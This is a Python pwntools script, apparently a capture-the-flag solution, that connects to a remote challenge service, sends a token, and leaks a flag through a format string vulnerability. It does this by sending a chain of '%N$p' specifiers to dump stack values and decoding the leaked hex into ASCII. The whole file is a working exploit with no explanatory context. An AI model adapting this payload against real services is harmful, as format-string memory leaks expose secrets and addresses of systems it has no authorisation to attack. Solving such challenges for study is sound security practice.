import argparse

from pwn import remote


HOST = "gateway.sanchoi.iahn.hanoi.vn"
PORT = 30037
DEFAULT_TOKEN = "<replace-me>"


def get_session(host: str, port: int, token: str):
    io = remote(host, port)
    io.sendline(token.encode())
    return io


def hex_to_ascii(hex_val: str) -> str:
    if hex_val in {"(nil)", "0x0"}:
        return ""
    try:
        raw = hex_val.replace("0x", "")
        if len(raw) % 2:
            raw = "0" + raw
        data = bytes.fromhex(raw)[::-1]
        return "".join(chr(b) for b in data if 32 <= b <= 126)
    except Exception:
        return ""


def exploit(host: str, port: int, token: str):
    io = get_session(host, port, token)
    io.recvuntil(b"Diagnostic Query):")

    # Leak a slice of stack values that contains the flag bytes.
    payload = " ".join(f"%{i}$p" for i in range(8, 25))
    io.sendline(payload.encode())

    io.recvuntil(b"Vibe_Core:\n")
    leaked = io.recvline().decode().strip()
    io.close()

    print("Raw leak:", leaked)
    decoded = "".join(hex_to_ascii(part) for part in leaked.split())
    print("Decoded:", decoded)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Leak the flag via a format string bug.")
    parser.add_argument("--host", default=HOST)
    parser.add_argument("--port", type=int, default=PORT)
    parser.add_argument("--token", default=DEFAULT_TOKEN)
    args = parser.parse_args()
    exploit(args.host, args.port, args.token)
